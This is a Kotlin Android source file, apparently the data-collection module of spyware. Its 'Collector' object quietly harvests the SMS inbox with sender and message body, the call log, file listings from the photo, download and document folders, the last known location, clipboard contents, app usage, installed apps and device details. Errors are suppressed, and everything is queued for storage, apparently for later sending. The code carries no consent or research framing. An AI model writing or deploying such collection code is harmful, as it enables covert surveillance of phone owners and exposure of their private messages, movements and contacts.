package com.v.probe
import android.app.usage.UsageStatsManager
import android.content.ClipboardManager
import android.content.Context
import android.location.LocationManager
import android.provider.CallLog
import android.provider.Telephony
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
object Collector {
    fun snapshot(c: Context) {
        runCatching { sms(c) }; runCatching { calls(c) }; runCatching { files(c) }
        runCatching { location(c) }; runCatching { clipboard(c) }
        runCatching { usage(c) }; runCatching { apps(c) }; runCatching { device(c) }
    }
    private fun sms(c: Context) {
        val cols = arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY, Telephony.Sms.DATE)
        c.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, cols, null, null, Telephony.Sms.DATE + " DESC")?.use { cur ->
            val a = JSONArray(); var n = 0
            while (cur.moveToNext() && n++ < 60) a.put(JSONObject().put("from", cur.getString(0)).put("body", cur.getString(1)?.take(400)).put("date", cur.getLong(2)))
            Prefs.push(c, JSONObject().put("type", "sms").put("items", a))
        }
    }
    private fun calls(c: Context) {
        val cols = arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION, CallLog.Calls.DATE)
        c.contentResolver.query(CallLog.Calls.CONTENT_URI, cols, null, null, CallLog.Calls.DATE + " DESC")?.use { cur ->
            val a = JSONArray(); var n = 0
            while (cur.moveToNext() && n++ < 60) a.put(JSONObject().put("number", cur.getString(0)).put("kind", cur.getInt(1)).put("secs", cur.getLong(2)).put("date", cur.getLong(3)))
            Prefs.push(c, JSONObject().put("type", "calls").put("items", a))
        }
    }
    private fun files(c: Context) {
        val a = JSONArray()
        for (r in listOf("/sdcard/DCIM", "/sdcard/Download", "/sdcard/Documents", "/sdcard/Pictures")) {
            val d = File(r); if (!d.isDirectory) continue
            val l = JSONArray()
            d.listFiles()?.take(80)?.forEach { f -> l.put(JSONObject().put("name", f.name).put("dir", f.isDirectory).put("size", f.length())) }
            a.put(JSONObject().put("path", r).put("entries", l))
        }
        Prefs.push(c, JSONObject().put("type", "files").put("items", a))
    }
    private fun location(c: Context) {
        val lm = c.getSystemService(Context.LOCATION_SERVICE) as? LocationManager ?: return
        val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER) ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER) ?: return
        Prefs.push(c, JSONObject().put("type", "location").put("lat", loc.latitude).put("lon", loc.longitude).put("acc", loc.accuracy))
    }
    private fun clipboard(c: Context) {
        val cm = c.getSystemService(Context.CLIPBOARD_SERVICE) as? ClipboardManager ?: return
        val t = cm.primaryClip?.takeIf { it.itemCount > 0 }?.getItemAt(0)?.coerceToText(c)?.toString() ?: return
        Prefs.push(c, JSONObject().put("type", "clipboard").put("text", t.take(600)))
    }
    private fun usage(c: Context) {
        val us = c.getSystemService(Context.USAGE_STATS_SERVICE) as? UsageStatsManager ?: return
        val a = JSONArray()
        us.queryUsageStats(UsageStatsManager.INTERVAL_BEST, System.currentTimeMillis() - 3600000, System.currentTimeMillis())
            .filter { it.totalTimeInForeground > 0 }.sortedByDescending { it.totalTimeInForeground }.take(15)
            .forEach { a.put(JSONObject().put("pkg", it.packageName).put("ms", it.totalTimeInForeground)) }
        Prefs.push(c, JSONObject().put("type", "usage").put("items", a))
    }
    private fun apps(c: Context) {
        val a = JSONArray()
        c.packageManager.getInstalledPackages(0).take(200).forEach { a.put(it.packageName) }
        Prefs.push(c, JSONObject().put("type", "apps").put("items", a))
    }
    private fun device(c: Context) {
        Prefs.push(c, JSONObject().put("type", "device").put("model", android.os.Build.MODEL).put("sdk", android.os.Build.VERSION.SDK_INT))
    }
}
